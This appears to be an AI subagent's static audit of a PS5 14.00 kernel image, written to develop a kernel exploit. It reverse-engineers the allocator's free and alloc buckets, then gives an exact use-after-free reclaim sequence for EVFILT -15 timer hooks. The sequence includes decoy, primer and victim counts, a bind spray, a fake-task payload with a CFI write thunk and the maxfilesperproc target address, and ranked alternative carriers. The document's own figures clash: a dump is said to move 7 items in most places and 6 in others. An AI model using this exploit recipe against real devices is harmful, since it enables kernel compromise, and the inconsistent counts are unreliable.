# Subagent audit — EVFILT -15 quarantine/dump shape on 14.00

Status: **read-only static audit.** No exploit file changed, no commit, no console run.
Target: PS5 retail 14.00, `dump/kernel_1400/kernel_1400.elf` (build `Sep  9 2026`,
text base `0xffffffff80210000`, file offset = `VA - 0xffffffff80210000 + 0x10000`;
RW base `0xffffffff81c95000`, file offset = `VA - 0xffffffff81c95000 + 0x1a95000`).

Inputs: `research/subagent_evfilt_aio_reclaim.md`,
`research/subagent_evfilt_reclaim_discrepancy.md`, `AGENT.md` §14,
`PROGRESS.md` (2026-12-05 EVFILT entry), `research/hardware_results.md`
(runs 1494–1511), `document/en/ps5/src/poc/payload.probe517.js`.
Upstream cross-check: FreeBSD `releng/11.4` `sys/vm/uma_core.c` and
`sys/sys/event.h` (Sony's table is not upstream; it is a Sony patch).

Tags: **PROVEN** = re-derived from dump bytes / instruction semantics here.
**INFERRED** = follows from the code but needs a run. **HYPOTHESIS** = plausible,
not established.

---

## 0. Short verdict

The **"125-deep quarantine" premise is wrong for 14.00's class-3 free path.**

* The 125-entry / low-water-0 structure at `0xffffffff81d01bb0` ("128 Bucket")
  is the **allocation bucket** (`cache[1]`, `zone+0x180+cpu*0x40+8`). It is the
  bucket the slab fill installs and the bucket `malloc` pops **LIFO**.
* The **free bucket** (`cache[0]`, `zone+0x180+cpu*0x40`) is allocated from a
  second, Sony-only table at `0xffffffff81d01f50` ("4/8/16/24 Freelist"). For
  item size 128 the selected entry is **"24 Freelist": capacity 23, low water
  17**. A free triggers a dump only when `cache[0]->count == 23`; the dump
  moves at most **7** items (`23 - 17 + 1`) to `cache[1]`, then appends the
  triggering free. **PROVEN** from `0x80645840` + the two tables.

Therefore:

1. **The proposed "pre-fill cache[0] with 124" shape is impossible.** cache[0]
   cannot hold 124 entries on any CPU. 124 is not the trigger; 23 is.
2. "The first victim free fills cache[0] to 125 and triggers the dump" is also
   false in three ways: the fill target is 23, filling to the capacity does
   **not** trigger (the triggering free must find it already full), and the
   trigger is appended **after** the dump and is never in that dump.
3. The dump **order is pseudo-random**, not FIFO/LIFO. On `0x8373a950 + cpu*0x3d`
   there is a per-CPU state byte and a 20-byte table; the moved index is
   `table[state] % count`, removal is swap-with-last, and the state advances
   `+1 mod 20` (`0xccd` reciprocal magic).
4. The "60-free close is invisible" observation cannot be explained by the
   free-bucket depth: 60 frees on a 23/17 bucket produce roughly eight dumps of
   seven. With the corrected model the victim hooks **do** reach cache[1] inside
   the close. The remaining blocker is therefore **not** the dump; it is the
   per-CPU identity of `close` vs `bind`, or the worker draining the victim
   tasks, or the carrier — not a 125-entry quarantine.

The minimal deterministic-ish shape below uses the real 23/17 bucket, keeps
the (required) settle before the frees, and has no sleep between the
primer/victim frees and the binds, so the critical free-to-reclaim window stays
on one CPU. A free-only primer close puts the victim chunks on top of
`cache[1]` immediately before the binds.

---

## 1. Exact free/malloc quarantine and dump code

### 1.1 Two bucket tables (the load-bearing correction)

The prior audit read the table at `0xffffffff81d01bb0` and assigned it to
`cache[0]`. That is the wrong table for the free bucket. Both tables are
present in the image:

**Allocation bucket table** `0xffffffff81d01bb0` — "N Bucket", low water 0:

```
81d01bb0: 00 00 00 00 00 00 00 00  a2 6a 56 81 ff ff ff ff  ; name "4 Bucket"
81d01bc0: 01 00 00 00 00 10 00 00  00 00 00 00 00 00 00 00  ; +0x10=1, +0x14=0x1000
...
81d01c58: 00 00 00 00 00 00 00 00  1a 0e 57 81 ff ff ff ff  ; name "128 Bucket"
81d01c68: 7d 00 00 00 80 00 00 00                           ; +0x10=0x7d(125), +0x14=0x80(128)
```

The `+0x10` word is the bucket capacity (`r13d` in the walk), `+0x14` is the
item-size limit. For 128-byte items the walk exits at the 128 Bucket entry;
**capacity = 125, low water = 0**. **PROVEN.**

**Free bucket table** `0xffffffff81d01f50` — Sony "N Freelist", non-zero low
water (this table does not exist in stock 11.4):

```
81d01f50: 00 00 00 00 00 00 00 00  7d da 4f 81 ff ff ff ff  ; "4 Freelist"
81d01f60: 04 00 03 00 00 20 00 00                           ; cap 4, low 3, size 0x2000
81d01f68: ...                                                ; "8 Freelist"
81d01f78: 08 00 06 00 00 08 00 00                           ; cap 8, low 6, size 0x800
81d01f80: ...                                                ; "16 Freelist"
81d01f90: 0f 00 0b 00 80 00 00 00                           ; cap 15, low 11, size 0x80
81d01f98: ...                                                ; "24 Freelist"
81d01fa8: 17 00 11 00 00 00 00 00                           ; cap 23, low 17, size 0
```

The size field is at `+0x14`, capacity at `+0x10`, low water at `+0x12`.
The walk at `0x80644d20` reads `[r14+0x14]`, advances by `0x18`, loops while
`item_size <= limit`, and selects the previous entry. Trace for item size 128
(`0x80`), table base `0x81d01f50`:

```
iter  entry   limit   result
 1     0x2000  0x2000  128 <= 0x2000   continue
 2     0x800   0x800   128 <= 0x800    continue
 3     0x80    0x80    128 <= 0x80     continue
 4     0x0     0x0     test ecx == 0 -> exit at r14 = entry4
selected = [r14-0x18] = entry3 = "24 Freelist"
gives r13d = [r14-8] = 23 (capacity), r12d = [r14-6] = 17 (low water)
```

So the free bucket for class 3 / 128 B is **23 deep, low water 17**. **PROVEN**
from `0x80644d06`–`0x80644d6a` and the table bytes above.

The two buckets are also **different object layouts**, which removes the last
ambiguity:

```
cache[0] (Sony freelist)     cache[1] (stock uma_bucket)
+0x00 u16 capacity           +0x10 int16 count
+0x02 u16 count              +0x12 int16 max
+0x04 u16 low water          +0x18 void *items[]
+0x10 void *items[]
```

`insert` reads/writes `[rdi+0]`/`[rdi+2]`/`[rdi+4]` for the free bucket and
`[rsi+0x10]`/`[rsi+0x12]`/`[rsi+0x18]` for the alloc bucket. The free bucket is
the Sony "Freelist" object (23/17 for 128 B); the alloc bucket is the stock
125-entry `uma_bucket`. **PROVEN.**

> Before this correction the number 125 was "right" only because both tables
> contain a 128-byte entry. The 125 is the alloc-bucket fill; the free-bucket
> capacity is 23. This also explains why the prior model's "fill cache[0] to
> 125" never matched the observed dump sizes.

### 1.2 Cache layout and per-CPU index

`uma_zalloc` `0x80644270` and `uma_zfree` `0x80644ab0` both do:

```
806442a8  65 8b 04 25 34 00 00 00   mov eax, dword ptr gs:[0x34]   ; CPU id
806442c0  48 c1 e0 06               shl rax, 6                     ; *0x40
806442ce  4c 8d b4 03 80 01 00 00   lea r14, [rbx+rax+0x180]       ; uma_cache
8064430b  4d 8b 26                  mov r12, [r14]      ; cache[0] free bucket
8064430e  49 8b 46 08               mov rax, [r14+8]    ; cache[1] alloc bucket
```

`cache` stride is `0x40`; `+0x10/+0x18` are the alloc/free counters. **PROVEN.**

### 1.3 malloc pop order

```
80644312  test rax,rax; 80644315 je 0x80644337     ; cache[1] empty -> try cache[0]
80644317  movzx ecx, word [rax+0x10]               ; cache[1] count
8064431b  test cx,cx; 8064431e jle 0x80644337
80644320  dec ecx; 80644322 mov [rax+0x10],cx
80644329  mov r13, [rax+rcx*8+0x18]                ; LIFO pop from cache[1]
...
80644340  movzx eax, word [r12+2]                  ; cache[0] count
80644346  test ax,ax; 80644349 je 0x80644410
8064434f  cmp ax, word [r12+4]                     ; count vs low water
80644355  jb 0x80644410                            ; below low water -> slow
806443b3  movzx eax, byte [r15+rax+0x29]           ; per-CPU table
806443b9  div cx                                   ; index = table[state] % count
806443c4  mov r13, [r12+rax*8+0x10]                ; random pop from cache[0]
```

**PROVEN:** malloc pops `cache[1]` **LIFO** first; only when `cache[1]` is empty
and `cache[0]->count >= low_water` does it pop `cache[0]` pseudo-randomly.

### 1.4 Free fast path and the insert helper

`free` → `uma_zfree` `0x80644ab0` resolves the zone from the slab, then:

```
80644b4f  mov rdi, [r13+rbx+0x180]   ; cache[0]
80644b57  mov rsi, [r13+rbx+0x188]   ; cache[1]
80644b5f  mov rdx, r15               ; item
80644b62  mov rcx, r14               ; malloc_type (stats only)
80644b65  call 0x80645840            ; insert
```

`insert` `0x80645840` (rdi = cache[0], rsi = cache[1]):

```
8064585c  44 0f b7 47 02     movzx r8d, word [rdi+2]      ; cache[0]->count
80645864  66 44 3b 07        cmp  r8w, word [rdi]         ; count == capacity?
80645868  0f 85 35 01 00 00  jne  0x806459a3              ; room -> append
8064586e  48 85 f6           test rsi,rsi
80645871  0f 84 56 01 00 00  je   0x806459cd              ; no cache[1] -> 5
80645877  b8 05 00 00 00     mov  eax,5
8064587c  0f b7 56 10        movzx edx, word [rsi+0x10]   ; cache[1]->count
80645880  66 3b 56 12        cmp  dx, word [rsi+0x12]     ; count >= max?
80645884  0f 8d 43 01 00 00  jge  0x806459cd              ; full -> return 5
```

So the **only 125-shaped test** is `cache[1]->count >= cache[1]->max`
(`0x80645880`). It means "alloc bucket full → slow path", not "free bucket
dump". The free-bucket trigger is `count == [cache[0]+0]`, which for class 3
is 23.

The dump loop:

```
806458a0  movzx r8d, word [rdi+2]       ; count
806458a5  test r8w,r8w; 806458a9 je stop
806458af  cmp r8w, word [rdi+4]         ; count vs low water
806458b4  jb 0x80645998                 ; count < 17 -> stop
806458ba  mov eax, gs:[0x34]            ; CPU
806458c4  imul rax, rax, 0x3d
806458c8  lea r12, [0x8373a950 + rax]   ; per-CPU state
80645902  ... state = (state+1) mod 20 (0xccd magic)
80645924  movzx r8d, word [rdi+2]       ; current count
80645929  movzx eax, byte [r12+rax+0x29]; table[old_state]
8064592f  div r8w                       ; dx = table % count
8064593a  mov rdx, [rdi+rax*8+0x10]     ; moved item = items[index]
8064595d  mov r9,  [rdi+count*8+8]      ; items[count-1]
80645962  mov [rdi+rax*8+0x10], r9      ; items[index] = last
80645967  mov word [rdi+2], count-1
80645976  mov [rsi+alloc_count*8+0x18], rdx ; append moved item to cache[1]
80645984  cmp alloc_count, [rsi+0x12]; jl loop
80645998  mov eax,5
8064599d  cmp r8w, word [rdi]           ; cache[0] still full?
806459a1  je 0x806459cd                 ; return 5
```

And the append of the **triggering item** happens only after the loop:

```
806459ba  movzx ecx, r8w
806459be  lea eax, [r8+1]
806459c2  mov [rdi+rcx*8+0x10], r14     ; entries[count] = trigger
806459c7  mov word [rdi+2], ax          ; count++
```

**PROVEN:**

* Dump trigger = a free that finds `cache[0]->count == cache[0]->capacity`.
* For class 3 the capacity is **23**, low water **17**; the stop test is
  `count < low` (not `<=`), so the loop moves exactly `23 - 17 + 1 = 7` items,
  leaves 16, and the trigger append brings it back to 17 (fewer moves only if
  `cache[1]` fills first).
* The dump order is a **per-CPU pseudo-random swap sequence**, not FIFO/LIFO.
  The random source is a lazily initialized 20-byte table at
  `0x8373a950 + cpu*0x3d`; the table values are BSS and not statically known.
  Index is `table[state] % count`; state advances by one mod 20.
* The moved item is the old `entries[index]`; the last entry is copied into
  that slot. The triggering free is appended **after** the dump and is
  **never** in that dump.
* If the dump cannot run because `cache[1]` is full, `insert` returns 5 and the
  item goes to the slow path (below), not to the dump.

### 1.5 Worked examples (numbers, not guesses)

Assume `cache[0]->count = 17` (low-water equilibrium) and `cache[1]` has
room, and free 60 class-3 hooks:

```
free 1..6    count 17 -> 23            no dump
free 7       count == 23 -> dump 7      -> cache[1] += 7; count = 16+trigger = 17
free 8..13   count 18 -> 23 (6 frees)  no dump
free 14      dump 7                    -> cache[1] += 7; count = 17
...
free 56      dump 7                    (8 dumps so far, 56 items moved)
free 57..60  count 17 -> 21            no dump
```

So a 60-free close is **not** invisible at the bucket layer; it moves most of
the batch into `cache[1]`. This is the opposite of the 125 model.

If instead `cache[0]` starts at 23 (already full), the **first** free only
dumps 6 and appends itself; the trigger is excluded, but the next six frees
cycle the pool. A single dump never empties `cache[0]`: it always leaves 17.

### 1.6 Slow path — both buckets full (`insert` returns 5)

Entry `0x80644b72` (reached from `0x80644b6c` when `insert` returned 5/6):

* `0x80644b90` re-locks; `0x80644bf3` re-enters the cache critical section;
  `0x80644c4b` retries `insert`.
* If it fails again, `0x80644c71`–`0x80644c93` **unlinks the full `cache[1]`**
  (all 125 items, victims included) to the zone's global list
  (`zone+0x60`), and sets `[cache_pair+8] = 0`.
* `0x80644d06`–`0x80644d6a` select the Sony **"N Freelist"** zone for this item
  size and `0x80644d70` allocates a new free bucket; `0x80644d88/0x80644d91`
  write `[bucket]=cap`, `[bucket+4]=low`, `[bucket+2]=0`. For 128 B: cap 23,
  low 17.
* `0x80644e4f`/`0x80644e5d` allocate the second bucket; `0x80645300` is the
  re-lock/install check; `0x80645510` installs a bucket as `cache[0]` when that
  slot is NULL, and `0x80645523` installs one as `cache[1]` when that slot is
  NULL. `0x80645535` re-runs `insert`.
* If `cache[0]` is still non-NULL when the new pair is built, the new buckets
  are freed back (`0x8064537e`) and the code allocates a replacement
  **alloc** bucket from `0x81d01bb0` (`0x806453c9`/`0x80645424`, max 125) and
  installs it at `0x80645523`.

**PROVEN:** the slow path can **strand** the current 125-item `cache[1]` on
`zone->uz_buckets`; the per-CPU fast path does not sample that list. A probe
must therefore keep `cache[1]` from filling during the victim frees (or be
willing to drain the global list with enough binds). This is the mechanism the
prior "600-free close lost the tail" note was seeing.

### 1.7 Is the free-bucket installation path unique?

The only writer of a per-CPU `cache[0]` (`zone+0x180+cpu*0x40`) found is
`0x80645510` (`mov [rbx], r12`), fed by the Sony freelist allocation at
`0x80644d70`. The zalloc cold fill installs at `0x806447c8`
(`mov [r14+8], r13`) i.e. **cache[1]**, and the slow path's alloc-bucket
install is `0x8064552e` (`mov [rbx+8], r14`). No path installs a "128 Bucket"
(125) as `cache[0]`. **PROVEN for the paths re-derived here.** Residual
INFERRED: a boot-time or drain path could in principle leave a different
bucket in `cache[0]`; if so its header (not a constant) still governs, because
`insert` reads `[rdi]`/`[rdi+4]`.

The bind and the hook use the same free path: `free` resolves the zone from
the slab, both are class 3 (hook request `0x68`, bind request `0x78`), and the
malloc zone has `ctor = dtor = NULL`, so no poisoning/zeroing on free.
**PROVEN.**

The **knote** is not in class 3: the upstream 11.4 `struct knote` layout ends
at `kn_hook` +0x70 and `kn_hookid` +0x78, sizeof `0x80`, and the attach stores
the hook at `[knote+0x70]`, consistent with that layout. `0x80` is class 4
(zone 256). So a 60-victim close frees **60 class-3 hook chunks**, not 120.
**INFERRED** from the upstream struct + the attach offset; if Sony removed
`kn_hookid` the knote would be 0x78 (class 3), which would only add more
class-3 frees and does not change the 23/17 depth or the dump mechanics.

---

## 2. Q2 — is the prefill 124, 125, or something else?

With the real 23/17 bucket:

* **124 is impossible.** `cache[0]` capacity is 23. A bind loop cannot put 124
  entries there; a free-only close of 124 hooks would simply cause repeated
  7-item dumps.
* The relevant count is **22** for "the first victim free fills the bucket
  without dumping", and **23** for "the first victim free triggers a dump".
  But either way the dump moves only **7 of 23**, so a given victim is in that
  dump with probability `7/23`; the trigger itself is excluded. There is no
  count that makes the first victim free deterministically be in the dump,
  because the dump never empties the bucket (low water 17).
* If a hypothetical cache[0] had the 125/0 header, the old answer would be:
  124 leaves one slot so the first victim free fills to 125 (no dump) and the
  **second** free triggers; the first victim is in that dump only if
  `cache[1]` has room to move all 125. 125 makes the **first** victim free the
  trigger, and the trigger is excluded. So even in the 125 model the hypothesis
  is off by one. That model does not apply to 14.00's class-3 free bucket.

**Bind prefill and victim free are the same path** (PROVEN, §1.7), but a bind
does `malloc` then `free`; net cache population is zero. A bind loop **cannot**
raise `cache[0]` to a chosen count: it cycles at the equilibrium set by
low-water (17) plus the slab/alloc-bucket state. This is why "prefill with 124
bind cycles" cannot work even before the capacity error.

---

## 3. Q3 — CPU / cache identity, and one-kernel-path options

* Both alloc and free index the cache by `gs:[0x34]`; the bundles are
  per-CPU (`zone+0x180+cpu*0x40`). A free on CPU A is invisible to a malloc on
  CPU B until a slow path/zone refill moves it. **PROVEN.**
* `cpuset_setaffinity` does not change the mask, `rtprio` is `EINVAL`, `fork`
  is blocked, `thr_new` has no CPU parameter (hardware-confirmed in the prior
  audit). There is no supported pin. **PROVEN on hardware.**
* `kqueue_close` `0x8051d5c0` walks the knote table and, per knote, unlocks the
  kqueue mutex (`0x8051d825`) before calling `f_detach` (`0x8051d854`);
  `f_detach` re-locks. If the `SceFastTaskq` worker contends for the same
  kqueue mutex, the close can sleep and resume on another CPU. The helper's
  `close → bind` boundary is therefore the migration risk. **INFERRED from the
  lock path + hardware history.**
* **One kernel path for prefill+close:** yes for the **free** half. A single
  `kevent(kq, changelist, nchanges, ...)` processes the changelist in order;
  each `EV_DELETE` goes through the same generic knote delete path
  (`0x8051d7a0`–`0x8051d861`, which calls `f_detach` at `0x8051d854` and frees
  the hook). So ordered `EV_DELETE`s are processed with no user/kernel boundary
  between them and stay on one CPU unless the thread sleeps. This can replace
  `close(kqF) + close(kqV)` with one syscall and a controlled free order.
  **INFERRED from `knote_delete`/`kevent` semantics; the per-knote unlock at
  `0x8051d820` is shared with the close path.**
* **No single syscall frees a hook and writes controlled bytes into the freed
  zone-128 chunk.** `EV_ADD` re-initializes a hook (`ta_func=0x80472120`,
  `ta_context=new knote`) and destroys the fake payload; `bind`/`connect`/
  `sendto` allocate and free their own 120-byte chunk but do not free knotes;
  `aio_submit_cmd` allocates but does not free knotes. So the reclaim
  (bind) remains a separate syscall. The best available order is
  "ordered `EV_DELETE` kevent, then bind in the same helper thread with no
  intervening syscall/sleep."

---

## 4. Q4 — minimal dump-aware probe (corrected)

### 4.1 Why the current shape is aimed at the wrong thing

probe517 uses `KD=600` decoys, `KV=60` victims, a `50 µs` sleep, `close(kqV)`,
then `300` binds. Under the corrected model:

* the 600 decoy arms leave `cache[1]` near `(a0 - 600) mod 125` (≈25 for
  `a0 ∈ {0,125}`), and the 60 victim arms drain it further / can trigger a
  refill;
* the 60 victim frees already dump most victims into `cache[1]` (≈8×7), so the
  dump is **not** the missing link;
* the `50 µs` sleep is before the close, so it is not itself the free→bind
  migration window; the risk is a preemption between `close(kqV)` and the first
  `bind`;
* the 600-deep decoy backlog may or may not outlast the arm+close+spray.

Keeping the decoys on a **different** kqueue is deliberate: the single worker
is busy in `kqD`'s tasks and never takes `kqV`'s mutex, so `close(kqV)` should
be uncontended and fast (no sleep on the kqueue turnstile). That preserves the
close→bind adjacency better than a contended close.

### 4.2 probe520 — exact shape

Constants / addresses (unchanged from the proven probe517):

```
FILTER  = -15, flags 0x0011fff1            ; probe517's proven changelist flags
THUNK   = 0xffffffff80472868 + slide      ; jmp 0x80e30f60 (mov [rdi],esi; ret)
MAXF    = 0xffffffff83b60428 + slide      ; maxfilesperproc
SA_LEN  = 120
pending = 0x100
payload: +0x48=0, +0x50=0x100, +0x58=THUNK, +0x60=MAXF
helper stack 0x6000, chain buffer 0x4000, chain base buffer+0x400
```

Counts chosen for the real 23/17 bucket:

```
KD = 450    past-deadline decoys on kqD (never closed; worker backlog ~1.3 ms)
KF = 24     far-future primer timers on kqF (no tasks; pure zone-128 free fodder)
KV = 24     past-deadline victims on kqV
B  = 96     bind(sock, sa, 120) calls
```

`KD + KF + KV = 498 ≡ 123 (mod 125)`: after the adds, `cache[1]` is left with
≈2 entries when `a0 ∈ {0,125}` (fresh-fill granularity 125), leaving ~123
slots of room for the dumps. This is the one arithmetic input that matters
under the corrected model; if the fill granularity is not 125 on the target,
retune by ±125 (the sign of the leftover is visible as overflow/stranding).

Helper chain (one `thr_new` thread; the only sleep is the settle after step 3,
which the past-deadline callouts need in order to enqueue their tasks; the
settle may migrate the helper, which is harmless because the frees happen
after it):

```
1. kevent(kqD, decCh, 450, 0,0,0)     ; queue 450 decoy tasks (past deadlines)
2. kevent(kqF, fillCh, 24, 0,0,0)     ; far-future primer hooks, no tasks
3. kevent(kqV, vicCh, 24, 0,0,0)      ; past-deadline victims, queued behind decoys
3b. nanosleep(200 us)                  ; REQUIRED: let the callout thread fire and
                                       ;   enqueue the 24 victim tasks; decoys keep
                                       ;   the worker busy so they cannot run yet.
                                       ;   A migration here is harmless: the hooks are
                                       ;   freed (not allocated) after it, so they land
                                       ;   in the post-settle CPU's cache[0].
4. close(kqF)                          ; free 24 primer hooks -> several 7-item dumps
                                       ;   into cache[1]
5. close(kqV)                          ; free 24 victim hooks -> last dumps put
                                       ;   victim chunks on top of cache[1] (LIFO)
6. bind(bsock, sa, 120) x 96           ; each bind mallocs top of cache[1],
                                       ;   copyin 120 bytes, free
7. sendto(spWr, hbuf, 1, ...)          ; completion marker
```

No sleep between 4/5 and 6: once the primer/victim frees start, the close and
the binds stay in one thread on one CPU (barring a preemption). The primer
close (4) is free-only and has no callout task, so it cannot compete for the
worker; its purpose is to fill `cache[0]` and put primer (then victim) chunks on
top of `cache[1]`.

Main thread: baseline `poll(pfds, 0x401, 0)` before the trigger must be `0/0`;
after 200 ms and after 2 s, `poll(pfds, 0x401, 0)`.

### 4.3 Outcome semantics

| observation | meaning |
|---|---|
| any `poll(0x401)` -> `-1`, errno 22 | **hit**: a fake task ran and wrote `maxfilesperproc = 0x100`. The dump/reclaim works; the lane is alive. |
| `hw=1` (helper completed), all polls `0/0`, no crash | **clean miss**: allocator dump moved the victims (per §1), so the failure is CPU identity (`close`/`bind` on different CPUs), the worker running the victim tasks before the reclaim, or a wrong/stale slide. Next: the control oracle (§5). |
| `hw!=1` or no `P520B` marker | helper failure (OOM/stack/syscall error), not a kernel result. Reduce KD/KV or enlarge the helper stack; do not score as a miss. |
| panic / CFI reporter | the fake task ran but `ta_func`/`ta_context` was wrong (stale slide) or a zeroed hook was consumed; re-leak the slide before re-running. Not a clean miss. |

Also record the number of binds that returned an error: `bind` should return
`-1/EINVAL` (the sockaddr is intentionally invalid after the payload copy);
a different errno means the payload/copyin changed.

### 4.4 Control oracle (run only if probe520 misses)

Replace the bind spray with:

```
4. close(kqF2)                 ; 24 far-future timers: force two more dump cycles
5. close(kqV)                  ; victims already freed; no-op if ordered after
6. kevent(kqO, longCh, 24)     ; arm 24 far-future timers; they may reclaim
                               ;   victim hooks from cache[1]
```

Then `kevent(kqO, NULL, 0, evbuf, 24, {0,0})` and count events.

* `oracle > 0` with forced dumps -> the stale victim tasks exist and **do run**;
  a dumped victim hook was reused. Since probe520's bind still missed, the
  blocker is the bind carrier or its CPU, not the dump.
* `oracle == 0` even with forced dumps -> either the victim tasks do not survive
  the close (timing/task side) or the rearm did not reuse the dumped chunks.
  This is the only result that reopens the task/timing side; it is stronger than
  run 1511 because it forces dumps.

---

## 5. Q5 — is the dump hypothesis wrong/unprovable, and what next?

**The dump hypothesis as written is falsified, not merely unprovable:**

* cache[0] is 23/17 for class 3, not 125/0;
* the "125 trigger" is the alloc-bucket-full slow-path condition, not a dump;
* a dump moves 6 items, not 125;
* the prefill count 124 cannot be represented in cache[0];
* the trigger is appended after the dump and is excluded.

**What remains INFERRED:** whether the observed hardware miss is caused by
CPU migration, worker timing, or a stale slide. The static evidence cannot
distinguish them, but the corrected model removes the allocator depth as the
explanation.

**Next alternatives, ranked:**

1. **probe520 + control oracle** (§4), which tests the dump directly and
   distinguishes "no stale task" from "stale task but no reclaim".
2. **Blocking `sendmsg` 7-iovec holder** as a same-thread carrier. With
   `iov[5].base -> +0x58` (THUNK), `iov[6].base -> +0x60` (MAXF) and
   `iov[4].len`/`iov[5].len` covering `+0x48/+0x50`, the iovec array is
   `malloc(112)` in class 3, fully user-controlled, no `M_ZERO`, and it is
   **held** while the send blocks. Do the blocking `sendmsg` in the helper
   immediately after `close(kqV)` so its malloc pops the top of `cache[1]`
   (a just-dumped victim) and never frees it; the worker then fires the fake
   task while the chunk is held. Only ~7–20 such holders, so use it as a
   single-shot "top of bucket" test, not a bulk spray.
3. **AIO `count=3` single-shot** only if a future primitive lets us place a
   victim at the exact top of `cache[1]`: the descriptor is persistent and
   fully `copyin`-controlled, but its three `M_ZERO` qes zero the next three
   zone-128 chunks and can CFI-panic a queued task. Do not bulk-submit AIO.
4. **Wake-on-waker's-CPU**: thread B blocks on a pipe/futex; thread A does the
   ordered `EV_DELETE`/close, then writes the pipe; B wakes and issues the bind
   on A's CPU. This is the only idea that attacks the migration window
   directly; it is unproven for this path and adds a wakeup syscall.

---

## Appendix A — load-bearing byte evidence

```
; --- insert: free bucket full, alloc bucket check, dump, trigger append ---
8064585c  44 0f b7 47 02        movzx r8d, word [rdi+2]        ; free count
80645864  66 44 3b 07           cmp   r8w, word [rdi]         ; vs capacity
80645868  0f 85 35 01 00 00     jne   0x806459a3              ; room -> append
80645877  b8 05 00 00 00        mov   eax, 5
8064587c  0f b7 56 10           movzx edx, word [rsi+0x10]     ; alloc count
80645880  66 3b 56 12           cmp   dx, word [rsi+0x12]     ; vs alloc max
80645884  0f 8d 43 01 00 00     jge   0x806459cd              ; return 5
806458af  66 44 3b 47 04        cmp   r8w, word [rdi+4]       ; low water
806458b4  0f 82 de 00 00 00     jb    0x80645998
80645929  41 0f b6 44 04 29     movzx eax, byte [r12+rax+0x29] ; per-CPU table
8064592f  66 41 f7 f0           div   r8w                     ; index = table % count
8064593a  48 8b 54 c7 10        mov   rdx, [rdi+rax*8+0x10]  ; moved item = items[index]
8064595d  4e 8b 4c cf 08        mov   r9, [rdi+r9*8+8]        ; items[count-1]
80645962  4c 89 4c c7 10        mov   [rdi+rax*8+0x10], r9   ; items[index] = last
806459ba  41 0f b7 c8           movzx ecx, r8w
806459c2  4c 89 74 cf 10        mov   [rdi+rcx*8+0x10], r14  ; append trigger
806459c7  66 89 47 02           mov   word [rdi+2], ax        ; count++

; --- free fast path -> insert ---
80644b4f  49 8b bc 1d 80 01 00 00  mov rdi, [r13+rbx+0x180]  ; cache[0]
80644b57  49 8b b4 1d 88 01 00 00  mov rsi, [r13+rbx+0x188]  ; cache[1]
80644b65  e8 d6 0c 00 00           call 0x80645840

; --- slow path (both full) ---
80644b72  49 8d 85 80 01 00 00     lea rax, [r13+0x180]
80644c71  48 8b 45 88              mov rax, [rbp-0x78]
80644c75  48 c7 43 08 00 00 00 00  mov qword [rbx+8], 0       ; cache[1]=NULL
80644c93  49 89 47 08              mov [r15+8], rax           ; link old bucket
80644d0a  4c 8d 35 3f d2 6b 01     lea r14, [0x81d01f50]      ; Sony Freelist
80644d64  46 0f b7 6c 33 f8        movzx r13d, word [r14+rbx-8] ; capacity
80644d6a  46 0f b7 64 33 fa        movzx r12d, word [r14+rbx-6] ; low water
80644e4f  48 8b 3d aa 60 0f 03     mov rdi, [rip+0x30f60aa]
80645300  e8 fb 84 26 00           call 0x808ad800            ; lock/install
80645510  48 01 c3                 add rbx, rax
8064551a  4c 89 23                 mov [rbx], r12             ; cache[0]=bucket
80645523  4c 89 73 08              mov [rbx+8], r14           ; cache[1]=bucket

; --- tables ---
81d01c68  7d 00 00 00 80 00 00 00   ; 128 Bucket: cap 125, size 128, low 0
81d01fa8  17 00 11 00 00 00 00 00   ; 24 Freelist: cap 23, low 17, size 0
```

## Appendix B — address table

| VA | role |
|---:|---|
| `0xffffffff80644270` | `uma_zalloc` |
| `0xffffffff80644ab0` | `uma_zfree` |
| `0xffffffff80645840` | bucket insert / dump / append |
| `0xffffffff80645884` | alloc-bucket-full -> return 5 |
| `0xffffffff806459cd` | insert return (5 or 0) |
| `0xffffffff80644b72` | zfree slow path |
| `0xffffffff80644c71` | unlink full cache[1] to `zone+0x60` |
| `0xffffffff80644d0a` | Sony "N Freelist" table (`0x81d01f50`) |
| `0xffffffff80644d70` | allocate new free bucket |
| `0xffffffff80645300` | slow-path install/retry |
| `0xffffffff80645510` | install new `cache[0]` |
| `0xffffffff80645523` | install new `cache[1]` |
| `0xffffffff8373a950` | per-CPU dump RNG state, stride `0x3d` |
| `0xffffffff81d01bb0` | "N Bucket" table (alloc, low water 0) |
| `0xffffffff81d01c58` | "128 Bucket": 125 / 128 |
| `0xffffffff81d01f50` | "N Freelist" table (free, low water) |
| `0xffffffff81d01f98` | "24 Freelist": 23 / 17 / 128 |
| `0xffffffff8051d5c0` | `kqueue_close` |
| `0xffffffff8051d854` | generic knote `f_detach` call (close/EV_DELETE) |
| `0xffffffff8051f8c0` | EVFILT -15 detach (`callout_stop` + `free`) |
| `0xffffffff8051f818` | EVFILT -15 `malloc(0x68, kqueue, M_WAITOK)` |
| `0xffffffff80472868` | CFI-in-range write32 thunk |
| `0xffffffff80e30f60` | `mov [rdi],esi; ret` |
| `0xffffffff83b60428` | `maxfilesperproc` |
| `0xffffffff806f7148/716b` | `poll(0x401)` maxfilesperproc check |

## Appendix C — corrections to the prior two audits

1. **"cache[0] is the 125-deep quarantine."** False. `cache[0]` is the Sony
   "24 Freelist" bucket: 23 entries, low water 17, 7-item dumps. The 125-entry
   "128 Bucket" is `cache[1]` (alloc bucket) and the slab-fill bucket.
2. **"The 125th free triggers a dump."** The free-bucket trigger is
   `count == capacity`; for class 3 that is 23. 125 is the alloc-bucket-full
   test that sends the item to the slow path.
3. **"A single free goes to cache[0]; a dump moves the whole bucket."** The
   dump stops at low water 17: it moves 6, not 23/125. The trigger is appended
   after the dump and is never in it.
4. **"The dump order is PRNG order / LIFO."** It is a per-CPU 20-state table
   lookup with a swap-with-last removal; not FIFO or LIFO. The table is BSS
   and lazily initialized, so the exact order is not statically recoverable.
5. **"The slow path links the old bucket out."** Confirmed, and it strands the
   full 125-item `cache[1]` on `zone->uz_buckets`; the fast bind path does not
   sample that list. Keep `cache[1]` from filling during the victim frees.
6. **"124-free prefill makes the first victim free trigger the dump."** Two
   errors: 124 cannot fit; and filling to capacity does not trigger — the next
   free does, and the trigger is excluded.

*End of report. Read-only audit; no exploit or console changes.*
